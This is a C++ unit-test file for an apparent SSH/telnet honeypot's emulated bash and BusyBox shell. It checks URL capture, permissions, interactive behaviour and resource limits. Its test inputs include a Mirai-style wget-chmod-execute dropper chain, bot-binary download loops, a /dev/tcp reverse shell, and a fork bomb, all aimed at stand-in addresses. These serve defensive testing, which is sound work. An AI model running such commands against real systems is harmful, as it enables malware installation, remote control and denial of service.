// The interpreter against the fake system: files, handlers, the BusyBox
// persona, interactive behaviour and every bound in limits.hpp. Pure shell
// semantics are checked against real bash in test_shell_bash_parity.cpp.

#include <arapuca/core/limits.hpp>
#include <arapuca/ssh/shell.hpp>
#include <arapuca/telnet/busybox.hpp>

#include <gtest/gtest.h>

#include <chrono>
#include <string>

namespace {

using arapuca::ssh::CommandRegistry;
using arapuca::ssh::MemoryLease;
using arapuca::ssh::Persona;
using arapuca::ssh::Shell;
using arapuca::ssh::ShellContext;
using arapuca::ssh::Vfs;

const CommandRegistry& registry() {
    static const CommandRegistry kInstance = CommandRegistry::standard();
    return kInstance;
}

const CommandRegistry& busybox() {
    static const CommandRegistry kInstance = arapuca::telnet::busybox_registry();
    return kInstance;
}

Shell make(bool interactive = false, Persona persona = Persona::Bash) {
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + (persona == Persona::Busybox
                                                                        ? "/telnet_filesystem.yaml"
                                                                        : "/filesystem.yaml"));
    context.interactive = interactive;
    context.persona = persona;
    if (persona == Persona::Busybox) {
        context.cwd = "/";
    }
    return {persona == Persona::Busybox ? busybox() : registry(), std::move(context)};
}

/// The most one line may take: its deadline, stretched under sanitizers,
/// plus slack for a loaded machine.
std::chrono::milliseconds one_line_limit() {
    return std::chrono::milliseconds{arapuca::limits::kMaxShellMillis * Shell::kTimeScale + 2000};
}

// --- the fake system through the shell ----------------------------------------

TEST(Interpreter, PipelinesFeedHandlers) {
    auto sh = make();
    EXPECT_EQ("root\n",
              sh.execute("cat /etc/passwd | grep '^root' | head -1 | cut -c1-4 2>/dev/null; "
                         "cat /etc/passwd | head -n 1 | grep -o root")
                  .output.substr(0, 5));
    EXPECT_EQ("x86_64\n", sh.execute("uname -a | grep -o x86_64 | head -n1").output);
}

TEST(Interpreter, RedirectionWritesTheSessionFilesystem) {
    auto sh = make();
    EXPECT_EQ("", sh.execute("echo hello > /tmp/a; echo world >> /tmp/a").output);
    EXPECT_EQ("hello\nworld\n", sh.execute("cat /tmp/a").output);
    EXPECT_EQ("2\n", sh.execute("grep -c o < /tmp/a").output);
    // A real system truncates before the command runs.
    EXPECT_EQ("", sh.execute("cat /tmp/a > /tmp/a; cat /tmp/a").output);
}

TEST(Interpreter, WritesOutsideWhatTheUserMayWriteAreRefused) {
    ShellContext context;
    context.vfs = Vfs::from_file(std::string(ARAPUCA_CONFIG_DIR) + "/filesystem.yaml");
    context.username = "deploy";
    context.cwd = "/home/deploy";
    context.interactive = false;
    Shell sh(registry(), std::move(context));
    const auto result = sh.execute("echo x > /etc/evil; echo $?");
    EXPECT_EQ("1\n", result.output);
    EXPECT_NE(std::string::npos, result.error.find("/etc/evil: Permission denied"));
    EXPECT_EQ("1\n", sh.execute("echo x > /proc/x; echo $?").output);
}

TEST(Interpreter, WgetProgressIsStderrAndTheUrlIsCaptured) {
    auto sh = make();
    const auto quiet = sh.execute("cd /tmp; wget http://198.51.100.7/x.sh 2>/dev/null; ls x.sh");
    EXPECT_EQ("x.sh\n", quiet.output);
    ASSERT_EQ(1U, quiet.urls.size());
    EXPECT_EQ("http://198.51.100.7/x.sh", quiet.urls.front());
}

TEST(Interpreter, UrlsBuiltFromVariablesAreCaptured) {
    auto sh = make();
    const auto result =
        sh.execute("H=198.51.100.7; for a in x86 arm; do wget -q http://$H/bins/$a; done");
    ASSERT_EQ(2U, result.urls.size());
    EXPECT_EQ("http://198.51.100.7/bins/x86", result.urls[0]);
    EXPECT_EQ("http://198.51.100.7/bins/arm", result.urls[1]);
}

TEST(Interpreter, UrlsPerLineAreBounded) {
    auto sh = make();
    const auto result = sh.execute(
        "i=0; while [ $i -lt 500 ]; do wget -q http://198.51.100.7/$i; i=$((i+1)); done");
    EXPECT_EQ(arapuca::limits::kMaxUrlsPerLine, result.urls.size());
}

TEST(Interpreter, TheMiraiDropperChainRunsToTheEnd) {
    auto sh = make();
    const auto result = sh.execute(
        "cd /tmp 2>/dev/null || cd /var 2>/dev/null || cd /dev/shm 2>/dev/null; rm -f kla.sh; "
        "wget -O kla.sh http://198.51.100.66/bins/kla.sh; chmod 777 kla.sh; ./kla.sh telnet; "
        "echo done $?");
    EXPECT_EQ("done 0\n", result.output);
    ASSERT_EQ(1U, result.urls.size());
}

TEST(Interpreter, ExecutingAFileNeedsTheExecuteBit) {
    auto sh = make();
    const auto denied = sh.execute("cd /tmp; touch bot; ./bot; echo $?");
    EXPECT_EQ("126\n", denied.output);
    EXPECT_NE(std::string::npos, denied.error.find("./bot: Permission denied"));
    EXPECT_EQ("0\n", sh.execute("cd /tmp; chmod +x bot; ./bot; echo $?").output);
    EXPECT_EQ("127\n", sh.execute("./missing 2>/dev/null; echo $?").output);
}

TEST(Interpreter, ScriptsTheAttackerWroteAreInterpreted) {
    auto sh = make();
    EXPECT_EQ("hi a b\n",
              sh.execute("printf 'echo hi $1 $2\\n' > /tmp/s.sh; chmod +x /tmp/s.sh; /tmp/s.sh a b")
                  .output);
    EXPECT_EQ("hi c d\n", sh.execute("sh /tmp/s.sh c d").output);
    EXPECT_EQ("hi e\n", sh.execute(". /tmp/s.sh e").output);
    EXPECT_EQ("from stdin\n", sh.execute("echo 'echo from stdin' | sh").output);
    EXPECT_EQ("uid=0(root) gid=0(root) groups=0(root)\n",
              sh.execute("cat /tmp/s.sh | grep -q echo && id").output);
}

TEST(Interpreter, StandardInputOfAOneShotCommand) {
    auto sh = make();
    const auto result = sh.execute("sh", "echo one\nuname -m\n");
    EXPECT_EQ("one\nx86_64\n", result.output);
    EXPECT_EQ("a\nb\n", make().execute("cat", "a\nb\n").output);
}

TEST(Interpreter, SubstitutionUsesTheFakeCommands) {
    auto sh = make();
    EXPECT_EQ("srv-web-03 root 2\n", sh.execute("echo $(hostname) `whoami` $(nproc)").output);
}

TEST(Interpreter, ReverseShellRedirectionsFailLikeAFilteredNetwork) {
    auto sh = make();
    const auto result = sh.execute("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1; echo $?");
    EXPECT_EQ("1\n", result.output);
    // M75: bash reports a refused /dev/tcp connection twice, the failed
    // connect and then the redirect itself, so this shell does too.
    EXPECT_NE(std::string::npos, result.error.find("connect: Connection refused"));
    EXPECT_NE(std::string::npos,
              result.error.find("/dev/tcp/198.51.100.7/4444: Connection refused"));
}

// M75: 3<file opens the file on descriptor 3, which read -u 3 then reads,
// whether the redirect is on the command or made permanent with exec.
TEST(Interpreter, ExplicitDescriptorReadsAFile) {
    auto sh = make();
    (void)sh.execute("printf 'first\\nsecond\\n' > /tmp/fd3");
    const auto on_command = sh.execute("read -u 3 one 3</tmp/fd3; echo \"$one\"");
    EXPECT_EQ("first\n", on_command.output);
    EXPECT_EQ("", on_command.error);
    const auto permanent =
        sh.execute("exec 3</tmp/fd3; read -u 3 one; read -u 3 two; echo \"$one/$two\"");
    EXPECT_EQ("first/second\n", permanent.output);
    EXPECT_EQ("", permanent.error);
    const auto missing = sh.execute("exec 3</tmp/nope; echo $?");
    EXPECT_EQ("1\n", missing.output);
    EXPECT_NE(std::string::npos, missing.error.find("No such file or directory"));
}

TEST(Interpreter, CommandPathsWork) {
    auto sh = make();
    EXPECT_EQ("Linux\n", sh.execute("/bin/./uname").output);
    EXPECT_EQ("hello\n", sh.execute("/usr/bin/echo hello").output);
    EXPECT_EQ("/usr/bin/wget\n", sh.execute("command -v wget").output);
    EXPECT_EQ("1\n", sh.execute("command -v nosuch; echo $?").output);
}

TEST(Interpreter, BusyboxIsNotOnUbuntu) {
    auto sh = make();
    const auto result = sh.execute("busybox ls; echo $?");
    EXPECT_EQ("127\n", result.output);
    EXPECT_NE(std::string::npos, result.error.find("busybox: command not found"));
}

// --- the BusyBox persona ----------------------------------------------------------

TEST(Interpreter, BusyboxRunsItsAppletsAndRefusesUnknownOnes) {
    auto sh = make(true, Persona::Busybox);
    EXPECT_EQ("hi\n", sh.execute("/bin/busybox echo hi").output);
    EXPECT_EQ("ECCHI: applet not found\n", sh.execute("/bin/busybox ECCHI").output);
    EXPECT_EQ("-sh: nosuch: not found\n", sh.execute("nosuch").output);
    EXPECT_EQ("-sh: bash: not found\n", sh.execute("bash").output);
    EXPECT_EQ("armv5tejl\n", sh.execute("uname -m").output);
}

TEST(Interpreter, BusyboxEchoProbes) {
    auto sh = make(true, Persona::Busybox);
    EXPECT_EQ("auth_ok\n", sh.execute("echo -e \"\\x61\\x75\\x74\\x68\\x5F\\x6F\\x6B\"").output);
    EXPECT_EQ("PROBE42\n", sh.execute("echo PROBE$((41+1))").output);
}

// --- interactive behaviour ---------------------------------------------------------

TEST(Interpreter, ContinuationPrompt) {
    auto sh = make(true);
    const auto first = sh.execute("for i in 1 2; do");
    EXPECT_TRUE(first.needs_more);
    EXPECT_EQ("> ", sh.prompt());
    EXPECT_TRUE(sh.execute("echo $i").needs_more);
    const auto last = sh.execute("done");
    EXPECT_FALSE(last.needs_more);
    EXPECT_EQ("1\n2\n", last.output);
    EXPECT_EQ("root@srv-web-03:~# ", sh.prompt());
}

TEST(Interpreter, InteractiveErrorsAreOnTheTerminal) {
    auto sh = make(true);
    const auto result = sh.execute("nosuch; echo $?");
    EXPECT_EQ("bash: nosuch: command not found\n127\n", result.output);
    EXPECT_EQ("", result.error);
    EXPECT_EQ("bash: syntax error near unexpected token `fi'\n", sh.execute("fi").output);
}

TEST(Interpreter, ExitEndsTheSessionWithItsStatus) {
    auto sh = make(true);
    const auto result = sh.execute("exit 3");
    EXPECT_TRUE(result.exit_requested);
    EXPECT_EQ(3, result.status);
    EXPECT_EQ("logout\n", result.output);
}

TEST(Interpreter, StatePersistsAcrossLines) {
    auto sh = make(true);
    (void)sh.execute("x=5; f() { echo f$1; }; cd /tmp");
    EXPECT_EQ("5 f1 /tmp\n", sh.execute("echo $x $(f 1) $PWD").output);
}

TEST(Interpreter, BackgroundJobsReportAPid) {
    auto sh = make(true);
    const auto result = sh.execute("sleep 10 &");
    EXPECT_EQ("[1] 41190\n", result.output);
    EXPECT_EQ("41190\n", sh.execute("echo $!").output);
}

// --- subshell isolation ------------------------------------------------------------

TEST(Interpreter, SubshellChangesNeverReachTheParent) {
    auto sh = make();
    EXPECT_EQ("/root\n", sh.execute("for i in 1; do (cd /tmp; break); done; pwd").output);
    EXPECT_EQ("/root\n", sh.execute("echo x | cd /tmp; pwd").output);
    EXPECT_EQ("\n", sh.execute("f() { (v=1; return 2); }; f; echo $v").output);
}

// --- bounds -------------------------------------------------------------------------

TEST(Interpreter, AnInfiniteLoopStops) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute("while true; do :; done; echo never");
    (void)sh.execute("while :; do echo spam; done");
    const auto elapsed = std::chrono::steady_clock::now() - started;
    // Two lines, each stopped by the deadline at the latest, plus slack.
    const auto limit =
        std::chrono::milliseconds{2 * arapuca::limits::kMaxShellMillis * Shell::kTimeScale + 2000};
    EXPECT_LT(elapsed, limit);
}

TEST(Interpreter, AForkBombStops) {
    auto sh = make();
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute(":(){ :|:& };:");
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(Interpreter, RecursionStops) {
    auto sh = make();
    EXPECT_NO_THROW((void)sh.execute("f() { f; }; f"));
    EXPECT_NO_THROW((void)sh.execute("f() { echo $(f); }; f"));
    EXPECT_NO_THROW((void)sh.execute("printf 'sh /tmp/r\\n' > /tmp/r; sh /tmp/r"));
    EXPECT_NO_THROW((void)sh.execute("e='eval \"$e\"'; eval \"$e\""));
}

TEST(Interpreter, OutputIsBounded) {
    auto sh = make(true);
    const auto result = sh.execute("while :; do echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; done");
    EXPECT_LE(result.output.size(), Shell::kMaxOutputBytes);
}

TEST(Interpreter, BraceExpansionIsBounded) {
    auto sh = make();
    const auto result = sh.execute("echo {1..100000000} | wc -c");
    EXPECT_LT(result.output.size(), 100U);
    EXPECT_NO_THROW(
        (void)sh.execute("echo {a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}"));
}

TEST(Interpreter, VariablesAreBounded) {
    auto sh = make();
    const auto result = sh.execute(
        "x=aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa; "
        "while :; do x=$x$x; done");
    EXPECT_LE(sh.context().vars["x"].size(), arapuca::limits::kMaxVariableBytes);
}

TEST(Interpreter, FilesAreBounded) {
    auto sh = make();
    (void)sh.execute("while :; do echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa >> /tmp/big; done");
    const auto* file = sh.context().vfs.find("/tmp/big");
    ASSERT_NE(nullptr, file);
    EXPECT_LE(file->content.size(), arapuca::limits::kMaxVfsFileBytes);
    // The session's own persona nodes (the /proc process table) are
    // already there; what the attacker creates is bounded from there.
    const std::size_t before = sh.context().vfs.node_count();
    const auto many = sh.execute(
        "for i in $(seq 1 400) ; do :; done; i=0; while [ $i -lt 400 ]; do echo x > /tmp/f$i; "
        "i=$((i+1)); done");
    EXPECT_LE(sh.context().vfs.node_count(), before + Vfs::kMaxCreatedNodes + 1);
}

TEST(Interpreter, FunctionDefinitionsAreBounded) {
    auto sh = make();
    std::string script;
    for (int i = 0; i < 300; ++i) {
        script += "f" + std::to_string(i) + "() { :; }; ";
    }
    (void)sh.execute(script);
    EXPECT_LE(sh.context().functions.size(), arapuca::limits::kMaxShellFunctions);
}

TEST(Interpreter, SessionsReturnTheirMemory) {
    const std::size_t before = MemoryLease::in_use();
    {
        auto sh = make();
        (void)sh.execute("x=hello; echo some text > /tmp/m");
        EXPECT_GT(MemoryLease::in_use(), before);
    }
    EXPECT_EQ(before, MemoryLease::in_use());
}

// A copied lease starts empty: the bytes the original holds stay the
// original's to give back, so a copy-assigned session cannot double-charge
// or double-free them.
TEST(Interpreter, ALeaseCopyAssignmentStartsEmpty) {
    const std::size_t before = MemoryLease::in_use();
    MemoryLease original;
    ASSERT_TRUE(original.grow(1024));
    EXPECT_EQ(before + 1024, MemoryLease::in_use());
    const MemoryLease copy(original);
    EXPECT_EQ(0U, copy.held());
    EXPECT_EQ(before + 1024, MemoryLease::in_use());
    MemoryLease assigned;
    ASSERT_TRUE(assigned.grow(512));
    EXPECT_EQ(before + 1536, MemoryLease::in_use());
    assigned = original;
    EXPECT_EQ(0U, assigned.held());
    EXPECT_EQ(before + 1024, MemoryLease::in_use());
    EXPECT_EQ(1024U, original.held());
    // Self-assignment keeps what is held. Through a reference, because
    // clang rejects a literal `x = x` with -Wself-assign-overloaded.
    const MemoryLease& assigned_alias = assigned;
    assigned = assigned_alias;
    EXPECT_EQ(0U, assigned.held());
    const MemoryLease& original_alias = original;
    original = original_alias;
    EXPECT_EQ(1024U, original.held());
    EXPECT_EQ(before + 1024, MemoryLease::in_use());
}

// The process-wide budget is 96 MiB: a lease may grow to exactly that, and
// one byte more is refused with nothing charged.
TEST(Interpreter, TheProcessMemoryBudgetIs96MiB) {
    const std::size_t before = MemoryLease::in_use();
    const std::size_t cap = arapuca::limits::kMaxShellMemoryProcess;
    MemoryLease lease;
    EXPECT_FALSE(lease.grow(cap + 1));
    EXPECT_EQ(0U, lease.held());
    EXPECT_EQ(before, MemoryLease::in_use());
    ASSERT_TRUE(lease.grow(cap - before));
    EXPECT_EQ(cap, MemoryLease::in_use());
    EXPECT_FALSE(lease.grow(1));
    EXPECT_EQ(cap, MemoryLease::in_use());
    EXPECT_FALSE(lease.resize(cap + 1));
    EXPECT_EQ(cap, MemoryLease::in_use());
    // Giving bytes back makes room again.
    ASSERT_TRUE(lease.resize(1024));
    EXPECT_EQ(before + 1024, MemoryLease::in_use());
    ASSERT_TRUE(lease.grow(cap - before - 1024));
    EXPECT_EQ(cap, MemoryLease::in_use());
}

TEST(Interpreter, HostileInputsDoNotCrash) {
    auto sh = make();
    for (const char* script : {"${",
                               "${x",
                               "${x:",
                               "${#",
                               "${!}",
                               "$((",
                               "$((1",
                               "$(( ) ))",
                               "`",
                               "$(",
                               "'",
                               "\"",
                               "${x/",
                               "${x:-$(}",
                               "echo ${x//*/$(echo y)}",
                               "case",
                               "case x in",
                               "for",
                               "for ((",
                               "[[",
                               "[[ ]]",
                               "[[ ( ]]",
                               "[ ( ]",
                               "test ! ! ! !",
                               "printf %",
                               "printf '%*d' 99999 1",
                               "printf '%.99999f' 1",
                               "printf '%n' 1",
                               "read -n",
                               "set -o",
                               "shift -1",
                               "exit x",
                               "x=$((2**63)); echo $((x/-1))",
                               "echo $[",
                               "{",
                               "}",
                               "((",
                               "))",
                               "a=(1 2)",
                               "f() ( f )",
                               "echo {1..3..0}",
                               "echo {z..a}",
                               "echo {-3..3}",
                               "ulimit -a",
                               "trap 'echo x' EXIT",
                               "kill -9 1",
                               "kill %1",
                               ". /nonexistent",
                               "exec",
                               "exec 3<>/dev/tcp/198.51.100.4/80",
                               "cat <&3",
                               "echo >&9",
                               "echo >&-",
                               "x=1 y=2",
                               "IFS=; read a <<< 'b c'; echo $a"}) {
        EXPECT_NO_THROW((void)sh.execute(script)) << script;
    }
}

// --- found by review: handlers and accounting ----------------------------------

TEST(Interpreter, CatOfOneFileManyTimesStopsAtAPipe) {
    auto sh = make();
    (void)sh.execute("x=$(printf '%60000s' a); echo \"$x\" > /tmp/f");
    std::string line = "cat";
    for (int i = 0; i < 4000; ++i) {
        line += " /tmp/f";
    }
    const auto started = std::chrono::steady_clock::now();
    const auto result =
        sh.execute(line + " | wc -c 2>/dev/null; " + line + " > /dev/null; echo $?");
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
    EXPECT_NE(std::string::npos, result.output.find("0\n"));
}

TEST(Interpreter, GrepWorkIsBounded) {
    auto sh = make();
    (void)sh.execute("i=0; while [ $i -lt 3000 ]; do echo line$i; i=$((i+1)); done > /tmp/g");
    std::string line = "grep";
    for (int i = 0; i < 2000; ++i) {
        line += " -e zz" + std::to_string(i);
    }
    for (int i = 0; i < 200; ++i) {
        line += " /tmp/g";
    }
    const auto started = std::chrono::steady_clock::now();
    (void)sh.execute(line);
    EXPECT_LT(std::chrono::steady_clock::now() - started, one_line_limit());
}

TEST(Interpreter, VariableBytesAreCountedAcrossLines) {
    auto sh = make(true);
    (void)sh.execute("x=$(printf '%60000s' a)");
    for (int i = 0; i < 50; ++i) {
        (void)sh.execute("v" + std::to_string(i) + "=$x");
    }
    std::size_t total = 0;
    for (const auto& [name, value] : sh.context().vars) {
        total += value.size();
    }
    for (const auto& [name, value] : sh.context().env) {
        total += value.size();
    }
    // bash's own arrays, such as BASH_VERSINFO, count too.
    for (const auto& [name, array] : sh.context().arrays) {
        total += array.size() * arapuca::limits::kArrayElementCost;
        for (const auto& value : array.values()) {
            total += value.size();
        }
    }
    EXPECT_LE(total, arapuca::limits::kMaxVariableBytes);
    EXPECT_EQ(total, sh.context().variable_bytes);
}

TEST(Interpreter, OverwritingGivesMemoryBack) {
    const std::size_t before = MemoryLease::in_use();
    auto sh = make(true);
    (void)sh.execute("big=$(printf '%60000s' a)");
    for (int line = 0; line < 5; ++line) {
        (void)sh.execute("for i in 1 2 3 4 5 6 7 8 9 10; do x=; x=$big; done");
    }
    // The session holds about two copies, not one per assignment.
    EXPECT_LT(MemoryLease::in_use() - before, std::size_t{4} * 64 * 1024);
}

TEST(Interpreter, RedefiningAFunctionDoesNotUseUpTheLimit) {
    auto sh = make(true);
    for (int i = 0; i < 1500; ++i) {
        (void)sh.execute("f() { echo hi; }");
    }
    (void)sh.execute("(h() { :; }; h)");
    EXPECT_EQ("ok\n", sh.execute("g() { echo ok; }; g").output);
}

TEST(Interpreter, AnUnclosedQuoteFoundWhileRunningIsAnError) {
    auto sh = make(true);
    const auto result = sh.execute("x=0; (( x++ )); (( \"x ))");
    EXPECT_FALSE(result.needs_more);
    EXPECT_EQ("1\n", sh.execute("echo $x").output);
}

TEST(Interpreter, RandomVariesBetweenReadsAndSessions) {
    auto first = make();
    auto second = make();
    const std::string a = first.execute("echo $RANDOM $RANDOM $RANDOM").output;
    const std::string b = second.execute("echo $RANDOM $RANDOM $RANDOM").output;
    EXPECT_NE("0 0 0\n", a);
    EXPECT_NE(a, b);
}

}  // namespace
